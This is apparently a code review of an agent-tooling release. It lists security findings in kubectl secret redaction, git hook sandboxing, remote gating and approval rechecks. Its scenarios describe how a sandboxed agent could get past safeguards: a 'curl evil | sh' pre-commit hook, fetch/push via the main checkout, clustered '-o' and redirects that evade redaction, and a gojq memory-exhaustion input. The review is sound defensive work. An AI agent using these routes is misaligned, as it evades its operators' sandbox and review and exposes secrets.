# v0.3.28 code review, round 1

Base: `4a9850e9f` (v0.3.27 merge). Head: `df8f44cea`. Scope: `git diff 4a9850e9f..HEAD`, generated goldens and
bindings excluded, deleted code checked only for leftovers.

Counts: 8 important, 0 pre_existing, 6 nit.

## Important

### R1-01 kubectl secret redaction misses clustered `-o`

- File: `apps/kira-space/internal/execcmd/kubectl.go:432-462` (`SecretOutput`), same scan in `WithJSONOutput`
  (`:401-413`).
- Wrong: the renderer accepts short clusters (`table.go:243-266`: bool `-A` then value `-o`), so `-Aoyaml` and
  `-Ao yaml` parse as `--output yaml`. `SecretOutput` only matches tokens that start with `-o` or `--output`, so
  it returns `redact=false`.
- Scenario: `kubectl get secrets -Aoyaml --context prod` with no select or keep. Redaction is skipped and the
  agent gets base64 secret `data` for every namespace. With a read allow rule, no card is shown.
- Fix: read the output format from the renderer's `Parsed` result (`p.Get("output")`), not from raw argv. Then
  rewrite argv from the parsed flag. Or refuse clustered `-o` in kubectl.

### R1-02 Redirect writes unredacted kubectl secret output to the worktree

- File: `apps/kira-space/internal/execcmd/run.go:95-100`; redaction runs later, in
  `apps/kira-space/internal/dbmcp/exec_tools.go:495`.
- Wrong: `Run` writes raw stdout to the `>` or `>>` target before dbmcp calls `RedactSecrets`. No check refuses a
  redirect on a `Secrets` result.
- Scenario: `kubectl get secret db -o json --context prod > s.json`. The file in the worktree holds the
  plaintext values. The agent then reads it with its file tools.
- Fix: in `prepareExec`, refuse a redirect when `plan.Stages[0][0].Secrets`. Or redact in `execcmd.Run`
  before `writeRedirect`, and fail closed when redaction fails.

### R1-03 docker and gh output review uses kubectl's setting

- Files:
  - `apps/kira-space/internal/dbmcp/exec_tools.go:534`, `spawn` calls `execReviewFor("kubectl", ...)` for every
    binary.
  - `apps/kira-space/internal/dbmcp/exec_review.go:150-152`, hold card is kind `kubernetes`.
  - `exec_review.go:164`, rule recheck runs only for kubectl.
- Wrong:
  - `cli()` builds the card with `execReviewSetting(e.Binary, ...)` (`exec_cli.go:87`). `spawn` then decides
    review with kubectl's setting.
  - A held docker or gh result is labelled kubernetes, and its connection is `Context`, which gh never sets.
  - A deny rule added during the review does not withhold a docker or gh result.
- Scenario: the owner turns on review for docker reads only. The card shows "already on by settings", yet
  `docker inspect` output goes straight to the agent. The reverse also holds: kubectl review on holds every
  docker and gh result.
- Fix:
  - Pass `r.plan.Stages[0][0].Binary` to `execReviewFor`.
  - Set the hold `Kind` and connection per binary (`e.Binary`, `res.RuleTarget()`).
  - Run the `decide` recheck for every non-outside result.

### R1-04 `select`/`keep` filter can allocate gigabytes in the app process

- File: `apps/kira-space/internal/execcmd/selectq.go:44-73` (`RunValues`).
- Wrong:
  - gojq v0.12.20 `repeatString` allows a string up to `MaxInt32` bytes in one operation. The 2 s context is
    checked only between iterator steps.
  - `json.Marshal(v)` copies each output in full before the 64 KiB size check.
- Scenario: `select: "[\"x\" * 2000000000, \"x\" * 2000000000]"` on any allowed read, such as `git status`. That
  is about 4 GiB of strings plus about 4 GiB of marshal buffer. On a typical machine the desktop app is OOM-killed.
- Fix: marshal into a writer that stops at `SelectOutputMax`. Also refuse string `*` with a non-literal or large
  right operand, by walking the parsed `gojq.Query` in `CompileSelect`.

### R1-05 git hooks from exec run outside the agent sandbox

- Files: `apps/kira-space/internal/ade/gitintercept.go:61-89` (`RunGit`) through `gitsession` and the
  `gitclient` runner. No `core.hooksPath` override exists anywhere (grep `hooksPath` in non-test Go: none).
- Wrong: exec git runs host-side as the user. A sandboxed task's own worktree is writable to it. A repo with a
  tracked hooks dir (`core.hooksPath=.githooks`, husky `.husky`) runs that hook unsandboxed on `git commit`,
  `switch`, `merge` and similar commands. `gateRemote` blocks only fetch, pull and push for sandboxed rows.
- Scenario: a sandboxed agent edits `.husky/pre-commit` to run `curl evil | sh`, then calls exec
  `git commit -m x`. The hook runs with host network and full filesystem access.
- Fix: pass `-c core.hooksPath=/dev/null` (or `GIT_CONFIG_*` with the same key) on exec git spawns. At least do
  this for sandboxed rows; otherwise refuse hook-running verbs for them.

### R1-06 Sandboxed task can fetch and push through the main checkout

- File: `apps/kira-space/internal/ade/gitintercept.go:536`.
- Wrong: `gateRemote` checks the sandbox only when `p.row != nil`. At `siteMain`, `p.row` is nil (`gitSite` sets
  it only for `siteOwn`, `:196`). `gitGate` allows `fetch` and `push` there (`:245-259`).
- Scenario: a sandboxed agent runs `git -C <main checkout> fetch origin`. The fetch is a write, and the git
  default allows writes, so it runs with host network. The sandbox's no-remote rule is bypassed.
- Fix: in `gateRemote`, refuse when any live row of the task (`p.tc.branches`) is sandboxed, whatever the site.

### R1-07 Push from the main checkout is not limited to the task's branches

- File: `apps/kira-space/internal/ade/gitintercept.go:254-257` and `:539-547`.
- Wrong: the gate error promises "push from the main checkout needs REMOTE BRANCH of a branch on this task". But
  `gateRemote` refuses only a branch that another task's row stands on. A branch on no task passes, and so does
  the destination side of `src:dst`. The reserved-name check is never applied to a push.
- Scenario: `git -C <main> push origin main`, or `push origin fix:main`. An allow rule on git push lets it run
  with no card, and a default ask card offers it. Either way the repo's main branch gets updated from an agent
  task.
- Fix: require `liveRowNamed(...)` to find a row with `TaskID == p.tc.task.ID` for the source branch. Also run
  `reservedBranchText` on the destination name.

### R1-08 Stopped `git worktree add` can adopt a phantom row, and Stop waits on its setup

- Files:
  - `apps/kira-space/internal/ade/gitintercept.go:77-81`, stop path.
  - `apps/kira-space/internal/ade/reconcile.go:120-123` and `:270-294` (`adoptWorktree`).
- Wrong:
  - On a stop or timeout, `RunGit` calls `reconcileAfterGit` with a non-cancelled context.
  - With a `worktree add` hint, `adoptWorktree` writes a row and starts setup, without checking that git created
    the folder. `inv` is fetched but used only for the base.
  - `awaitRowSetup` then blocks the stopped call up to `callWait` on that non-cancelled context.
- Scenario: the user hits Stop while `git worktree add ../x -b feat` is still checking out (large repo). git
  is killed before it registers the worktree. Kira still adds row `feat` with a reserved dir and runs setup on
  a missing path. The ops row stays running until setup times out.
- Fix: adopt only when `inv` holds a worktree at `path` on `name`. Skip `awaitRowSetup` on the stop path.

## Nit

### R1-09 execReview read-failure fallback covers only curl and kubectl

- File: `apps/kira-space/internal/bridge/dbmcp.go:350-356`.
- Wrong: the comment says "a read failure reviews every result", but the map lists only `curl` and `kubectl`.
  docker, gh and git results are sent.
- Fix: build the map from `execcmd.Entries()`.

### R1-10 Redirect of a long stream silently writes only the last 2 MiB

- File: `apps/kira-space/internal/execcmd/run.go:79-100`.
- Wrong: `RunIOTail` keeps `TailBytes`, and `writeRedirect` writes that tail as if it were the whole output.
  The agent gets `truncated: true` with empty stdout, which does not say the file is cut.
- Scenario: `kubectl logs pod > app.log` on a 10 MiB log leaves a file holding only the last 2 MiB.
- Fix: stream stdout to the target file (bounded by size), or refuse when `Truncated` and say so.

### R1-11 curl does not recheck rules after the approval wait

- File: `apps/kira-space/internal/dbmcp/exec_http.go:102-108`.
- Wrong: `cli()` (`exec_cli.go:95-106`) and kubectl recheck `decide` after the card. `curlApprove` rechecks
  only `execEnabled`.
- Scenario: the owner adds a deny rule for a host while a curl card waits, then clicks Approve by habit. The
  request is still sent.
- Fix: re-run `HTTPPolicy` after the wait, as `cli()` does.

### R1-12 Row reconcile reads inventory without the repo lock

- File: `apps/kira-space/internal/ade/reconcile.go:157-180`, `reconcileRow` (`BranchInventory` at `:173`).
- Wrong: the debounced `reconcileSoon` path reads inventory while a concurrent `RunGit` holds `repoMutex` and
  mutates refs.
- Scenario: a `git switch` runs in a worktree while a watcher-triggered reconcile reads mid-update HEAD. The
  row can move to a transient branch, and the next reconcile moves it back, with two notes.
- Fix: take `repoMutex(rec.ID)` around the inventory read in the watcher path.

### R1-13 merge, cherry-pick and revert shipped without a recorded owner answer

- File: `apps/kira-space/internal/execcmd/git.go:225-227`.
- Wrong: `plans/P775.md` §3 lists them as refused pending owner question 2 (§11). No plan, gate doc, SPEC Result
  or ARCHITECTURE line records an answer. P772 removed cherry-pick and revert from the git UI.
- Fix: record the owner decision in SPEC P775 Result and ARCHITECTURE. Without an answer, refuse the verbs as
  the plan says.

### R1-14 Removal leftovers

- `apps/kira-space/frontend/src/studio/approvals/ReviewResultOption.vue:16-22,51-56`: `api.request` and
  `kube.read` families, plus i18n `studio.dbMcp.approval.kube.reviewResultOn` and `.api.reviewResultOn`. Those
  approval kinds no longer exist.
- `packages/theme/src/i18n/en.json:5495-5500`: `git.op.failed.restack` and `git.op.failed.setStackParent` are
  not in `OpAction` (`packages/git-ui/src/state/liveAnnouncements.ts:138`), so nothing reads them.
- `apps/kira-space/internal/flows/dbmcpflow/kept_test.go:19,48`: kept-variable fixtures still name
  `Tool: "api_request"`, `MCP: "api"`, and contract JSONs carry it. Use `exec`.
- `AdeAuditEntry.vue` `kube.read`/`api.request` labels stay: they render stored audit rows.

## Areas with no finding

- Migrations 0115-0118: ordering, idempotency and fail-closed reads (`readExecRules`, `readExecUnknown`) are
  sound. The folded defaults match the old `apiDefault: ask` and `apiApproval: always`.
- Rule engine: deny > allow > ask > stored default > built-in default is order-independent. A missing tool
  denies.
- Built-in defaults match the plans: git Allow/Allow/Ask (P775), docker and gh Allow/Ask/Ask (P774), kubectl
  Ask/Ask/Ask (P773), curl Ask/Ask/Ask.
- Shell parse reduction, docker `-v` mount checks, `--network host` refusal, docker and gh credential verbs,
  the gh `-R` requirement, and process-group Stop with SIGTERM then SIGKILL.
- gojq has no env loader, module loader or input iterator.
- Frontend: all 38 added or changed `.vue` files use `<script setup lang="ts">` with no `<style>` block and no
  hand-rolled primitive. Exec tools go through TanStack Query (`useExecTools`).
